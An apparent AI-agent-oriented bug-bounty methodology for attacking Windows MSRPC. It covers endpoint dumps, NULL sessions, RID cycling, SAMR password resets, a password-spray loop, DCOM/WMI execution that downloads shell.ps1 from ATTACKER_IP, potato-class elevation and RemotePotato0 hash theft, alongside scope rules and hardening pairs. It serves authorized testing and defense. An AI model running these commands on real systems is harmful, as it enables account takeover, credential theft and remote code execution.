---
technology: "MSRPC / DCE-RPC endpoint mapper"
kind: bug-bounty-methodology
audience: ai-agent
family: windows
version: 1.1
last-refresh: 2026-12-03
provenance: "evidence-grounded: 72 files / 558 command-context lines mined (135/msrpc nmap lines, rpcclient, lookupsid RID cycling, DCOM/potato chains, RemotePotato0). Upstream-verified: Samba rpcclient(1) man page (full command list, binding strings), fortra/impacket sources (rpcdump.py, samrdump.py, lookupsid.py, dcomexec.py), Microsoft IRunningObjectTable docs, Project Zero DCOM relay research, RemotePotato0 README. 2026-11-12. Enrichment 2026-12-03 (FastAPI-standard expansion): added server-side VULNERABLE/SECURE pairs, noise/scope discipline, verified CVE quick table, and falsifiable-claims closeout; grounded against Microsoft docs (RpcServerRegisterIfEx / interface-registration-flags / RPC interface restriction, RestrictRemoteSam security-policy page, KB5004442 DCOM hardening CVE-2021-26414), MSRC/third-party advisories for CVE-2022-26809 and the 2026 RPC Runtime patch cluster (CVE-2026-23669, -83894, -118737), and the PetitPotam/CVE-2021-36942 coercion record. URLs in ## References."
source: "six2dez/pentest-book (enumeration/ports.md, no license — rewritten with attribution), accessed 2026-11-13; enrichment sources (Microsoft Learn, MSRC, support.microsoft.com, vendor advisories) consulted 2026-12-03 and listed under ## References"
---

# MSRPC bug bounty methodology

Target model: an anonymous directory service on 135/tcp (and
`\pipe\epmapper` over 445) that hands out bindings to per-interface RPC
endpoints on dynamic high ports; every interface carries its own auth and
authz policy. Authorization assumed for anything destructive; each phase
below leads with its read-only variant. Companion overview: [[rpc|MSRPC]].

In practice the surface splits into three families: **enumeration**
(lookupsid RID cycling, samrdump, netexec `--rid-brute`), **execution**
(wmiexec/dcomexec riding DCOM objects), and **coercion/elevation**
(the potato family — GodPotato, RemotePotato0). rpcclient itself is
chronically underused relative to how much it yields, which is exactly
why it belongs in the playbook.

## Triage table

| Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|
| Endpoint dump | 135 or 445 reachable | yes (anonymous by design) | Full interface UUID/binding inventory — Info→High |
| NULL session SAMR/SRVSVS | legacy host or lax restrictanonymous | yes | Users, shares, password policy — High |
| RID cycling (LSAT/SAMR) | any authenticated session (even locked-down) | n/a | Full user/group enumeration when LDAP is ACL-starved — Medium |
| SAMR password reset | delegated ACL (`setuserinfo ... 23`) | n/a | Account takeover — Critical |
| OXID resolver (ServerAlive2) | 135/DCOM reachable | yes | Host's network bindings = pivot map — Medium |
| DCOM exec (MMC20/ShellWindows) | valid account + remote DCOM/activation rights | n/a | Command execution — Critical |
| WMI exec (wmiexec) | admin-equivalent creds | n/a | SYSTEM shell — Critical |
| GodPotato class | SeImpersonate + Windows (local) | n/a | SYSTEM from service context — Critical |
| RemotePotato0 | shell + privileged user logged on (interactive) | n/a | Other-session NTLMv2 hash / relayed auth — Critical |
| RPC coercion (MS-EFSR/DFSNM/RPRN) | interface reachable (usually via 445 pipes) | yes | Forced NTLM to attacker — feeds relay |

Work top-down when phase results gate later phases.

**Where the money is (priority order).** On a fresh Windows target the payouts cluster in three bands. *Band 1 — authorization/ACL over-grant* (SAMR `setuserinfo` password reset, LSA secrets, delegated write ops): a single delegated-ACL mistake is account takeover or domain-wide impact, and it is pure configuration — no memory corruption, no exploit reliability concern. *Band 2 — execution and elevation* (DCOM/WMI exec with rights, the potato family on any SeImpersonate context, RemotePotato0 cross-session theft): Critical, but gated on a foothold or local primitive. *Band 3 — enumeration and coercion* (endpoint dump, NULL session, RID cycling, MS-EFSR/RPRN coercion feeding relay): individually Info→Medium, but they are the recon spine that makes Bands 1–2 reachable and they are almost always in scope because the mapper answers anonymously by design. Lead with the read-only Band 3 map, escalate into Band 1 the instant you hold any credential, and treat Band 2 as the post-foothold phase. The verb matters more than the interface: a *read* on SAMR is an enumeration finding; a *write* on the same interface is a takeover.

## Phase 0 — Endpoint dump (anonymous, non-destructive)

```bash
# Impacket rpcdump: 135 needs NO authentication (per its own source)
impacket-rpcdump 198.51.100.10
# Protocol: [MS-RPCE] Provider: EPMP  UUID: E1AF8308-5D1F-11C9-91A4-08002B14A0FA
# Protocol: [MS-SAMR] Provider: SAMR UUID: 12345778-1234-ABCD-EF00-0123456789AC ...
#           each entry carries its binding string (ncacn_ip_tcp port / pipe name)

# SMB-blocked? Same mapper over named pipes (445/139):
impacket-rpcdump 198.51.100.10 -port 445

# rpcclient path to the same data:
rpcclient -U '' -N 198.51.100.10 -c 'epmlookup; srvinfo; netshareenumall'
```

Decision points: map every UUID against the MS-OpenSpecs index — the UUID
list IS the attack surface inventory. Note which entries bind to high TCP
ports (ncacn_ip_tcp) vs pipes (ncacn_np) — that determines which egress
rules actually stop you. `srvinfo` answering anonymously already proves
NULL-session laxity.

Preconditions: 135/tcp or 445/tcp reachable; no credentials. Expected on a
healthy host: the dump still returns (the mapper is anonymous by design, per
rpcdump.py's own comment) — a *refusal* here means a filtered port or an
RPC-firewall product, itself worth noting. Evidence to capture: the full
`impacket-rpcdump` output saved to a file, plus the UUID→interface mapping for
every entry; name the risky interfaces individually in the report rather than
flagging "135 is open." The dump is non-destructive and single-request — never
loop it across a /24 to "confirm," one capture per host is the evidence.

## Phase 1 — NULL session probing

```bash
rpcclient -U '' -N 198.51.100.10
# rpcclient $> srvinfo          # OS version + server role (observed —
#                               # hardcoded "6.1" answers expose lab fakery too)
# rpcclient $> enumdomusers     # SAM dump via SAMR — legacy default, now rare
# rpcclient $> getdompwinfo     # password policy (min length, history)
# rpcclient $> netshareenumall  # shares incl. hidden
```

Expected on modern Windows: `NT_STATUS_ACCESS_DENIED` on most SAMR reads —
that denial is itself the finding boundary ("NULL blocked here"). On legacy
hosts and misconfigured members every success above is a reportable
information disclosure. NULL-session share listing via SMB (smbclient -N,
smbmap) is the sibling check — same authz family, different pipe.

## Phase 2 — Authenticated enumeration (RID cycling)

When you hold ANY domain credential (observed pattern: LDAP rights removed but
SAMR open; anonymous pipe access):

```bash
# Impacket lookupsid: LSAT SID-name brute, default max RID 4000
impacket-lookupsid 'example.com/user:P@ssw0rd@dc01.example.com'
# 500 EXAMPLE\Administrator (SidTypeUser)
# 501 EXAMPLE\Guest (SidTypeUser)  512 EXAMPLE\Domain Admins (SidTypeGroup) ...

# NetExec one-liner over SMB/SAMR (observed)
netexec smb dc01.example.com -u user -p 'P@ssw0rd' --rid-brute 10000

# rpcclient equivalents inside a session:
# rpcclient $> querydominfo; enumdomusers; enumdomgroups
# rpcclient $> queryuser administrator   # last-logon, pwd-last-set, RID
# rpcclient $> querydispinfo             # full display-info table
```

Non-destructive by construction (read-only lookups). Report value: complete
user/group inventory from a low-privilege context — combine with LDAP-starved
accounts to show the estate's real exposure.

Decision point — why RID cycling survives hardening: `RestrictRemoteSam`
(HKLM\System\CurrentControlSet\Control\Lsa, a REG_SZ SDDL string) gates the
*SAMR* enumeration path, and Windows 10 1607+/Server 2016+ ship a restrictive
non-DC default (`O:SYG:SYD:(A;;RC;;;BA)` — local Administrators only). But the
*LSAT* SID↔name translation used by `lookupsid` rides a different interface,
and the right to translate SIDs is granted to Authenticated Users on many
estates — so when SAMR `enumdomusers` returns `NT_STATUS_ACCESS_DENIED`, the
lookupsid RID brute frequently still succeeds. Test both; the delta between
them tells the defender exactly which control is missing. Evidence to capture:
the resolved SID→name table (cite exact RIDs/SIDs pulled), the account context
used, and the specific channel that answered (SAMR vs LSAT) — that last detail
is the remediation pointer.

## Phase 3 — Authenticated write operations via SAMR/LSA

The dangerous half of rpcclient — every command is one opnum call, gated only
by the target's ACLs:

```bash
rpcclient -U 'example.com\helpdesk' 198.51.100.10
# rpcclient $> setuserinfo victim 23 'NewP@ssw0rd'   # SAMR password reset
#               (observed — a support user had ForcePasswordReset
#                on audit2020; op 23 = UserInfo23 password set)
# rpcclient $> querysecret / setsecret               # LSA secrets (admin)
# rpcclient $> chgpasswd user old new                # SAMR change w/ current
```

Safe verify for the reset path: reset a canary account you provisioned
(`createdomuser` first), never a production identity. If scope grants a test
of a victim account, the evidence pair is the rpcclient transcript + a login
as the new password.

Credential-validation loop pattern (observed: lockoutThreshold=0):

```bash
for u in $(cat users.txt); do
  rpcclient -U "$u%CandidateP@ss" -c 'getusername;quit' 198.51.100.10 \
    | grep -q 'Authority' && echo "[+] $u"
done
# getusername returns the AUTHENTICATED name on success — password oracle
# without touching logon restrictions. Respect lockout policy first.
```

## Phase 4 — DCOM surface and OXID resolution

```bash
# Interface + opnum map with auth probing (observed)
impacket-rpcmap 'ncacn_ip_tcp:198.51.100.10[135]' -brute-opnums -auth-level 1 -opnum-max 5
# auth-level 1 = RPC_C_AUTHN_LEVEL_NONE: which opnums answer unauthenticated?
# IObjectExporter (MS-DCOM OXID resolver): opnum 3 ServerAlive, 5 ServerAlive2
```

ServerAlive2 returns the host's string bindings — enumerate them for
multi-homed/pivot discovery (a custom impacket script:
`from impacket.dcerpc.v5.dcomrt import IObjectExporter`, bind
`RPC_C_AUTHN_LEVEL_NONE`, parse `ServerAlive2`). Read-only, unauthenticated,
network-topology disclosure.

Decision point — what DCOM hardening changed under you: since KB5004442
(CVE-2021-26414, phased to enforced-by-default) a patched DCOM server demands
`RPC_C_AUTHN_LEVEL_PKT_INTEGRITY` or higher for *activation*, which breaks
naive low-auth-level activation chains — but Microsoft explicitly exempted
*anonymous* activation (`RPC_C_AUTHN_LEVEL_NONE`), and the OXID resolver
(`IObjectExporter::ServerAlive2`) still answers unauthenticated. So the
topology-disclosure read above survives the hardening; it is the authenticated
cross-session relay (RemotePotato0, Phase 6) that the hardening and its
follow-ups reshape. If `dcomexec` fails with an auth-level error, raise the
client's packet integrity level rather than assuming the object is gone.
Evidence to capture for the exec path: the `-silentcommand` marker output you
then read and delete, the account/rights used, and one `whoami` from the
spawned context — never leave the marker file behind.

DCOM command execution with valid rights (observed — svc account with
remote DCOM rights):

```bash
impacket-dcomexec -object MMC20 -silentcommand \
  'example.com/svc:P@ssw0rd@198.51.100.10' 'powershell.exe Invoke-WebRequest \
   -Uri http://ATTACKER_IP/shell.ps1 -OutFile C:\\Windows\\Temp\\s.ps1'
# objects: MMC20.Application, ShellWindows, ShellBrowserWindow
impacket-wmiexec example.com/administrator:'P@ssw0rd'@198.51.100.10   # WMI/DCOM shell
```

Non-destructive variant: `-silentcommand` a `whoami > C:\Windows\Temp\marker`
style payload you then read and delete, or a DNS/HTTP canary call instead of
a payload fetch.

## Phase 5 — Potato-class elevation (local, SeImpersonate)

Observed signature (GodPotato on NETWORK SERVICE → SYSTEM;
seen on eight distinct hosts):

```text
[*] HookRPC / Start PipeServer / Trigger RPCSS
[*] CreateNamedPipe \\.\pipe\<GUID>\pipe\epmapper
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046  (IUnknown/activation)
[*] DCOM obj OXID: 0x...
[*] Start Search System Token -> NT AUTHORITY\SYSTEM (Impersonation)
```

Mechanism (upstream): the tool fakes an OXID resolver/epmapper endpoint,
hooks the local RPC runtime, triggers `rpcss` DCOM activation so a
SYSTEM-context service authenticates to the attacker's endpoint, and
impersonates the resulting token (needs SeImpersonate). Report evidence: the
tool transcript showing `NT AUTHORITY\SYSTEM` + one `whoami` from the
elevated context.

## Phase 6 — RemotePotato0 (cross-session credential theft)

Preconditions: a shell (session 0, e.g. via WinRM) + a privileged user
logged on interactively (`query user` shows them). Steal their NTLMv2:

```bash
# attacker box: redirector must own port 135 (OXID resolution mirror)
sudo socat -v TCP-LISTEN:135,fork,reuseaddr TCP:ATTACKER_IP:9999
# target:  .\RemotePotato0.exe -m 2 -s <session-id> -x ATTACKER_IP -p 9999
#          [+] User hash stolen!   -> crack offline (hashcat 5600)
#          (observed, an interactive session)
```

Mechanism (upstream, won't-fix): DCOM activation with a CLSID that
impersonates the interactive user → OXID resolution redirected to the
attacker's 135 mirror → `IObjectExporter::ResolveOxid2` returns a binding to
the attacker → victim's authenticated `IRemUnknown2::RemRelease` call is
captured (mode 2 = hash) or relayed cross-protocol to ntlmrelayx (mode 0 →
LDAP/SMB/ECS). Safe verify: mode 3 capture server + your own test session —
never relay a real DA credential outside scope.

## Phase 7 — ROT enumeration (in-session discovery)

The Running Object Table lives in rpcss, session-scoped, mapping monikers to
running COM objects (`IRunningObjectTable::EnumRunning` →
`IEnumMoniker::Next` → `IMoniker::GetDisplayName`; `GetObject` to bind).
Enumerating it from a shell lists every running moniker-named object —
brokers, managers, office apps — with their display names, telling you which
in-session COM objects (and which owning identities) are reachable for
interface-level abuse. Read-only enumeration is the safe entry; treat any
`GetObject` on another user's object as the escalation experiment it is.
(No direct ROT tooling observed in the evidence base — the surface is upstream-documented
and unexploited; flagged as a gap, not a proven pattern.)

## Phase 8 — RPC coercion interfaces (feed for relay)

PetitPotam-class abuse lives on RPC interfaces usually reached over SMB
pipes (MS-EFSR via `\pipe\lsarpc`/efs, MS-DFSNM `NetrDfsAddStdRoot`,
MS-RPRN `RpcRemoteFindFirstPrinterChange`) — observed usage appears under the
relay workflows (coercer; PetitPotam.py;
NetExec coerce_plus reports `VULNERABLE, PetitPotam`). Detection
side for the report: those forced-auth events against your listener, with
the interface named. Kept brief here; full relay chain in the WinRM/SMB
methodologies.

## Code and configuration pairs — how the target gets this wrong

MSRPC bugs rarely live in a single source line the way a web injection does;
they live in how an interface is *registered*, how a DCOM object's *launch and
access ACLs* are set, and which *anonymity registry gates* an estate left
loose. These are the VULNERABLE/SECURE pairs that turn "135 is open" into a
root cause a triager can act on. Source access is not required to report them —
each has a wire-observable or ACL-readable tell — but the pair names the fix.

### Interface registered without a security callback (server source)

The most common server-side mistake is exposing an RPC interface with no
authentication gate at all. Microsoft's own guidance is that registering with
`RpcServerRegisterIfEx` + a security-callback function is "the most heavily
recommended way to check client credentials," and that when a callback is
present the runtime *automatically rejects unauthenticated calls* to that
interface.

```c
/* VULNERABLE — interface answers any caller, including NULL sessions.
   No callback, no RPC_IF_ALLOW_SECURE_ONLY: the runtime does no auth filtering. */
RpcServerRegisterIf(MyInterface_v1_0_s_ifspec, NULL, NULL);
RpcServerUseProtseqEp((RPC_WSTR)L"ncacn_ip_tcp", RPC_C_PROTSEQ_MAX_REQS_DEFAULT,
                      (RPC_WSTR)L"4747", NULL /* NULL SD = world-accessible */);

/* SECURE — security callback + secure-only flag; runtime rejects anonymous calls,
   and the callback re-checks the authenticated level/identity per call. */
RpcServerRegisterIfEx(MyInterface_v1_0_s_ifspec, NULL, NULL,
                      RPC_IF_ALLOW_SECURE_ONLY,   /* reject NULL-session / level-NONE */
                      RPC_C_LISTEN_MAX_CALLS_DEFAULT,
                      SecurityCallback);          /* calls RpcBindingInqAuthClient inside */
RpcServerRegisterAuthInfo(NULL, RPC_C_AUTHN_GSS_NEGOTIATE, NULL, NULL);
```

Caveats to encode: `RPC_IF_ALLOW_SECURE_ONLY` only proves the caller has *valid
credentials* — it does not prove privilege (a guest/low-priv account still
passes), so the callback must inquire the auth level/identity itself. Do **not**
set `RPC_IF_ALLOW_CALLBACKS_WITH_NO_AUTH` unless anonymous access is intentional;
it tells the runtime to hand *unauthenticated* calls to your callback instead of
rejecting them first. External tell: `impacket-rpcmap ... -auth-level 1`
(Phase 4) answering on an opnum is the wire-side evidence that an interface
accepts `RPC_C_AUTHN_LEVEL_NONE` — pair that observation with this pattern in
the report. Estate-wide, the `RestrictRemoteClients` policy ("RPC interface
restriction") is the blanket control that forces authentication on interfaces
that did not opt out.

### SAMR/LSA write ACL over-grant (configuration)

The Phase 3 `setuserinfo <user> 23 <password>` takeover is not a code bug — it
is an over-broad delegated ACL on the SAM object. The failure mode is handing a
helpdesk-style group reset/write rights that inherit onto privileged accounts.

```text
# VULNERABLE — a support group can reset any account, including tier-0 (observed):
#   Helpdesk  ->  Reset password / Write on  OU=Admins  (inherited, un-scoped)
# SECURE — write rights scoped to a non-privileged OU, tier-0 excluded by a
#   deny ACE or a Protected Users / AdminSDHolder boundary; password-reset
#   delegation never crosses the tier line.
```

Tell: `setuserinfo` on a canary you provisioned succeeding (safe verify,
Phase 3) proves the ACL, not just the protocol. Report the exact principal and
the object whose ACL granted it.

### Anonymous-enumeration registry gates (configuration pair)

Two LSA registry values decide how much a NULL session yields. Report the
*observed* NULL-session success alongside the gate that should have stopped it.

```text
HKLM\System\CurrentControlSet\Control\Lsa
  RestrictAnonymous      = 1   # block anonymous SAM/LSA name lookups & share enum
  RestrictAnonymousSAM   = 1   # block anonymous SAM account enumeration (default on, workstations)
  RestrictRemoteSam      = "O:SYG:SYD:(A;;RC;;;BA)"   # 1607+/2016+ non-DC default: admins only
  EveryoneIncludesAnonymous = 0
```

VULNERABLE: a legacy or downgraded host where `enumdomusers`/`netshareenumall`
answer a NULL session (Phase 1 successes) — frequently a missing/blank
`RestrictRemoteSam` or `RestrictAnonymous=0`. SECURE: the 1607+ default above,
under which SAMR reads return `NT_STATUS_ACCESS_DENIED` and the lookupsid path
(Phase 2 decision point) is the only residual channel. The finding is the
*delta* between what answered and what the default would have blocked.

### DCOM Launch/Access ACL + activation hardening (configuration pair)

DCOM command execution (Phase 4) and the potato relay (Phases 5–6) both ride
DCOM activation; the gates are the per-AppID Launch/Access permissions and the
machine-wide integrity-activation hardening.

```text
# VULNERABLE — permissive AppID + hardening disabled:
#   AppID {..} LaunchPermission/AccessPermission grants Authenticated Users (or worse)
#   HKLM\SOFTWARE\Microsoft\Ole\AppCompat
#     RequireIntegrityActivationAuthenticationLevel = 0   # CVE-2021-26414 hardening OFF
# SECURE — least-privilege AppID ACLs + hardening enforced:
#   RequireIntegrityActivationAuthenticationLevel = 1 (or absent -> defaults ENABLED)
#   => non-anonymous activation requires RPC_C_AUTHN_LEVEL_PKT_INTEGRITY or higher
```

Note the exemption that keeps OXID topology-disclosure alive regardless: the
hardening "does not affect anonymous activation" (`RPC_C_AUTHN_LEVEL_NONE`), so
`ServerAlive2` still answers. System-log events 10036–10038 are the defender's
telemetry for rejected low-level activations — cite them if you are inside an
authorized assessment and can read the target's log.

## Noise and scope discipline (what NOT to do at volume)

MSRPC tooling makes high-volume mistakes cheap, and every one of them is both a
detection trigger and a scope violation. Hold the line to single-request,
evidence-first testing:

- **Never run a credential-validation / RID loop before confirming lockout
  policy.** The `rpcclient getusername` password oracle (Phase 3) and
  `--rid-brute` differ: RID cycling is read-only and safe, but a *candidate-password*
  loop touches logon, and against a non-zero `lockoutThreshold` it locks out
  real users. Pull `getdompwinfo`/`querydominfo` first; if lockout is enforced,
  do not spray. `lockoutThreshold=0` is the only green light, and even then cap
  volume and announce it in the engagement log.
- **One endpoint dump per host, not per sweep.** rpcdump across a /24 to
  "inventory the estate" is a scanner signature with no added evidence value —
  the single capture already proves the finding. Enumerate breadth from the
  dump you have, not by re-dumping.
- **Potato / RemotePotato0 are local-primitive demonstrations, not payloads.**
  Prove SYSTEM/other-session identity with one benign command and stop; never
  stage persistence, never relay a real Domain Admin credential outside scope,
  and clean up every marker file and canary account you created.
- **Coercion is a listener experiment, not a broadcast.** Fire a single MS-EFSR /
  MS-RPRN / MS-DFSNM trigger at *your* listener to demonstrate forced auth; do
  not point production DCs at an attacker relay, and do not enumerate every
  coercion method against every host — one named interface + one captured
  forced-auth event is the proof.
- **No memory-corruption CVE "verification" by firing the exploit.** The RPC
  runtime RCE/UAF CVEs below are patch-state findings — assert them from build
  numbers and behaviour, not by throwing a wormable payload (CVE-2022-26809 is
  explicitly wormable) at a production host. Crashing `rpcss`/`lsass` is a DoS
  you were not authorized to cause.
- **Prefer `-c` one-shot command strings over interactive rpcclient loops** in
  automation — the Samba man page warns rpcclient "may core dump on invalid
  parameters," and a crashed client mid-session loses your evidence trail.

## Ports cheat-sheet additions (2026-11-13)

From six2dez/pentest-book enumeration/ports.md (no license — rewritten with attribution); module names verified against the metasploit repo, the msrpc-enum NSE against the nmap repo, CVE-2003-0352 against the NVD record, interface UUIDs against MS-OpenSpecs constants and this page's own rpcdump sample output. rpcclient NULL-session commands, the endpoint dump and OXID resolution were already covered in Phases 0–4 — skipped.

- **111 first: rpcbind as the service index** — before touching 135, `rpcinfo -p 198.51.100.10` asks the portmapper for every registered RPC program (nfs, mountd, statd, rusersd, …) with protocol and port — a one-line index of the box's RPC surface that frequently names services a TCP scan never surfaced, UDP-registered and dynamic high-port daemons included. NFS engagements live off this line.
- **NSE and framework equivalents for the Phase 0 dump** — nmap's `msrpc-enum` script walks the endpoint mapper the way impacket-rpcdump does; metasploit's auxiliary/scanner/dcerpc family covers the same ground per concern: `endpoint_mapper` (the dump itself), `hidden` (services reachable but not advertised by the mapper), `management` (Remote Management Interface discovery), `tcp_dcerpc_auditor` (probe every DCERPC service on a port).
- **Pre-patch era, for completeness: MS03-026** — the DCOM RPC interface buffer overflow (CVE-2003-0352, the Blaster/Nachi carrier; metasploit keeps it as exploit/windows/dcerpc/ms03_026_dcom) hit Windows NT 4.0 through Server 2003 via a malformed message to 135. A modern box answering for it is an unpatched-2003 story for the report's legacy section, not a plausible target class — know it for OT and residual-estate segments.

### Named-pipe / interface crib

Which pipe fronts which interface (the UUIDs are stable identifiers — match them against rpcdump output to name what you just bound to):

| Pipe (alias) | Interface | Backing process | UUID |
| --- | --- | --- | --- |
| lsarpc (lsass) | lsarpc / dssetup | lsass.exe | 12345778-1234-abcd-ef00-0123456789ab / 3919286a-b10c-11d0-9ba8-00c04fd92ef5 |
| samr (lsass) | samr | lsass.exe | 12345778-1234-abcd-ef00-0123456789ac |
| netlogon (lsass) | netlogon | Netlogon | 12345678-1234-abcd-ef00-01234567cffb |
| srvsvc (ntsvcs) | srvsvc (server service) | services.exe / svchost.exe | 4b324fc8-1670-01d3-1278-5a47bf6ee188 |
| wkssvc (ntsvcs) | wkssvc (workstation) | services.exe / svchost.exe | 6bffd098-a112-3610-9833-46c3f87e345a |
| svcctl (ntsvcs) | svcctl (service control) | services.exe | 367aeb81-9844-35f1-ad32-98f038001003 |
| spoolss | spoolss (spooler) | spoolsv.exe | 12345678-1234-abcd-ef00-0123456789ab |
| winreg | winreg (remote registry) | RemoteRegistry | 338cd001-2244-31f1-aaaa-900038001003 |
| eventlog (ntsvcs) | eventlog | Eventlog | 82273fdc-e32a-18c3-3f78-827929dc23ea |
| atsvc | atsvc (scheduler) | mstask.exe | 1ff70682-0a51-30e8-076d-740be8cee98b |
| browser (ntsvcs) | browser (computer browser) | Browser | 6bffd098-a112-3610-9833-012892020162 |
| epmapper | epm (endpoint mapper itself) | RpcSs | e1af8308-5d1f-11c9-91a4-08002b14a0fa |

The lsarpc-vs-samr UUID pair differs only in the final digit (`…9ab` vs `…9ac`) — copy binding strings exactly; one wrong digit lands you on the sibling interface.

## Reporting notes

- Endpoint-dump findings: attach the rpcdump output + the UUID→interface
  mapping and name the risky interfaces individually (EPM itself is by
  design anonymous — the finding is what ELSE is anonymous).
- RID-cycling severity anchors on context: with LDAP locked down it is the
  estate's user-list leak; cite the exact SIDs pulled.
- Potato/RemotePotato0: transcript with the SYSTEM/other-session identity
  plus one benign command output; never leave the marker files behind.
- rpcclient crash caveat (upstream man page): it "may core dump on invalid
  parameters" — prefer `-c` one-shot command strings in automation over
  long-lived interactive loops.

## Verified CVE quick table

Weighted to current-year advisories; memory-corruption CVEs are patch-state
findings (assert from build numbers, never by firing the exploit — see the
noise-discipline section). The *technique-defining* entries are the coercion and
DCOM-hardening rows, because they shape the live relay/elevation playbook rather
than a single patch.

| Component | CVE | Class / attacker view | Fix state |
|---|---|---|---|
| RPC Runtime (`rpcrt4`) | CVE-2026-23669 | Use-after-free in the RPC Runtime → RCE over the network by an authorized attacker; March 2026 patch cycle (CVSS ~8.8) | Patched (2026-03) |
| RPC Runtime (`rpcrt4`) | CVE-2026-83894 | Use-after-free (CWE-416) → elevation of privilege, CVSS ~7.0 | Patched |
| RPC Runtime (`rpcrt4`) | CVE-2026-118737 | Improper verification of a cryptographic signature (CWE-347) → RCE, CVSS ~8.1 | Patched |
| RPC Runtime (`rpcrt4`) | 2026 patch cluster | Multiple additional RPC-Runtime RCE/EoP/info-disclosure IDs across 2026 Patch Tuesdays (e.g. CVE-2026-26183 EoP, CVE-2026-20821 local info disclosure). Treat "patch level" as the finding, not any single ID | Patched (ongoing) |
| DCOM activation | CVE-2021-26414 | Server security-feature bypass; its hardening (KB5004442, now enforced-by-default) forces `PKT_INTEGRITY` on non-anonymous activation — reshapes the potato/relay surface, anonymous OXID still exempt | Hardening default-on |
| MS-EFSR coercion | CVE-2021-36942 ("PetitPotam") | Forced NTLM auth via `EfsRpcOpenFileRaw`/sibling EFSRPC calls over `\pipe\lsarpc`/efs; original patch blocked only the one call and relay remains possible via other EFSRPC funcs/pipes — a *live technique*, not a closed CVE | Partial; coercion class open |
| RPC Runtime (`rpcrt4`) | CVE-2022-26809 | Unauthenticated wormable RCE reachable over 135/445/any RPC transport; one-line legacy context — any host still answering for it is an unpatched-2022 story | Patched (2022-04) |
| DCOM RPC (legacy) | CVE-2003-0352 | MS03-026 Blaster-era 135 overflow; OT/residual-estate only (already in the ports cheat-sheet) | Patched (2003) |

Reading the table operationally: the RPC-Runtime memory-corruption rows are a
*patch-hygiene* argument — fingerprint the build, map it to the KB, report the
gap; do not weaponize. The coercion and DCOM-hardening rows are where the live
method is: PetitPotam-class forced auth still feeds relay chains on patched
hosts (switch EFSRPC function or named pipe), and the CVE-2021-26414 hardening
is the reason a naive low-auth-level DCOM relay fails while anonymous OXID
resolution keeps working. Audit the *deployed* patch level, not a changelog —
and never assert a kernel/runtime RCE from version strings alone without the
MSRC build mapping.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked
and could not break is evidence; a ticked checklist is not. Record the method,
the exact commands, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The endpoint mapper hands an anonymous caller the full interface inventory | `impacket-rpcdump` on 135 and 445-pipe both refuse or return nothing (filtered / RPC-firewalled) |
| A NULL session reads SAM/LSA/share data | `enumdomusers`/`getdompwinfo`/`netshareenumall` all return `NT_STATUS_ACCESS_DENIED` (Phase 1) |
| Any authenticated user can enumerate the whole directory by RID | both SAMR `enumdomusers` *and* the LSAT `lookupsid` brute are denied for a low-priv account (Phase 2) |
| A delegated/helpdesk principal can reset a privileged password | `setuserinfo <canary> 23` is denied, and no reset/write ACE on tier-0 objects is readable (Phase 3; SAMR/LSA ACL pair) |
| An interface answers unauthenticated requests | `impacket-rpcmap -auth-level 1` is rejected on every probed opnum; only anonymous-by-design EPM/OXID answer (Phase 4; interface-registration pair) |
| OXID resolution leaks the host's network bindings | `ServerAlive2` returns no usable string bindings / is unreachable (Phase 4) |
| A SeImpersonate context can reach SYSTEM via the potato chain | the fake-OXID/epmapper activation fails to yield a SYSTEM token on a patched host (Phase 5) |
| Another user's interactive session can be turned into a relayed/stolen hash | RemotePotato0 cannot complete cross-session activation under current DCOM hardening (Phase 6; DCOM activation-hardening pair) |
| A reachable RPC interface can be coerced into authenticating to an attacker | no MS-EFSR/MS-RPRN/MS-DFSNM trigger produces a forced-auth event at your listener (Phase 8) |

The claims you can rarely close from outside: the *server-side source* patterns
(the interface-registration pair above) and the exact *ACL* behind an observed success — name
those as inferences from the wire/ACL tell plus a remediation pointer, not as
proven source defects, unless the repo or host config is in scope.

## Appendix A — Tool map

- **Impacket rpcdump** — anonymous endpoint dump (135 / 445-pipe / RPC-proxy
  bindings). Phase 0.
- **Impacket samrdump** — SAMR user dump over `\pipe\samr` (RID, flags,
  pwd-last-set as CSV). Phase 2.
- **Impacket lookupsid** — LSAT RID brute (default max RID 4000). Phase 2.
- **Impacket rpcmap** — UUID/opnum enumeration incl. unauth probing. Phase 4.
- **Impacket dcomexec / wmiexec** — DCOM-object and WMI remote execution. Phase 4.
- **Samba rpcclient** — full MSRPC console (SAMR/LSARPC/SRVSVC/DRSUAPI
  command list in its man page); NULL session + write ops. Phases 1, 3.
- **NetExec** — `--rid-brute` enumeration, `coerce_plus` detection. Phases 2, 8.
- **GodPotato / RemotePotato0** — DCOM-activation elevation and cross-session
  theft. Phases 5, 6.
- **socat** — 135 mirror for RemotePotato0 OXID redirection. Phase 6.
- **PetitPotam / coercer** — RPC-interface coercion. Phase 8.

## Appendix B — Quick reference

```bash
impacket-rpcdump 198.51.100.10                          # anonymous interface inventory
rpcclient -U '' -N 198.51.100.10 -c srvinfo             # NULL session probe
impacket-lookupsid 'example.com/u:p@dc01.example.com'   # RID cycling
netexec smb dc01.example.com -u u -p p --rid-brute 10000
rpcclient -U 'example.com\helpdesk' 198.51.100.10       # setuserinfo victim 23 '<newpass>'
impacket-rpcmap 'ncacn_ip_tcp:198.51.100.10[135]' -brute-opnums -auth-level 1
impacket-dcomexec -object MMC20 example.com/svc:p@198.51.100.10 '<cmd>'
impacket-wmiexec example.com/admin:p@198.51.100.10
```

Binding-string crib: `ncacn_ip_tcp:host[port]`, `ncacn_np:host[\pipe\samr]`,
options `[sign,seal,krb5,spnego,ntlm,schannel]`; the same interface UUID
reached over 135, 445-pipe, or 593/RPC-proxy is still the same attack
surface.

## References

Verification trail for the 2026-12-03 enrichment (primary sources consulted;
load-bearing claims — flag semantics, registry defaults, hardening behaviour,
CVE fix state — grounded here).

Server-side interface / RPC hardening:
- Microsoft Learn — RpcServerRegisterIfEx (security callback is the recommended credential check; runtime auto-rejects unauthenticated calls when a callback is present): https://learn.microsoft.com/en-us/windows/win32/api/rpcdce/nf-rpcdce-rpcserverregisterifex
- Microsoft Learn — Interface registration flags (`RPC_IF_ALLOW_SECURE_ONLY`, `RPC_IF_ALLOW_CALLBACKS_WITH_NO_AUTH`, `RPC_IF_SEC_NO_CACHE` semantics): https://learn.microsoft.com/en-us/Windows/Win32/rpc/interface-registration-flags
- Microsoft Learn — Controlling client authentication / Writing an authenticated SSPI server: https://learn.microsoft.com/en-us/windows/win32/rpc/controlling-client-authentication
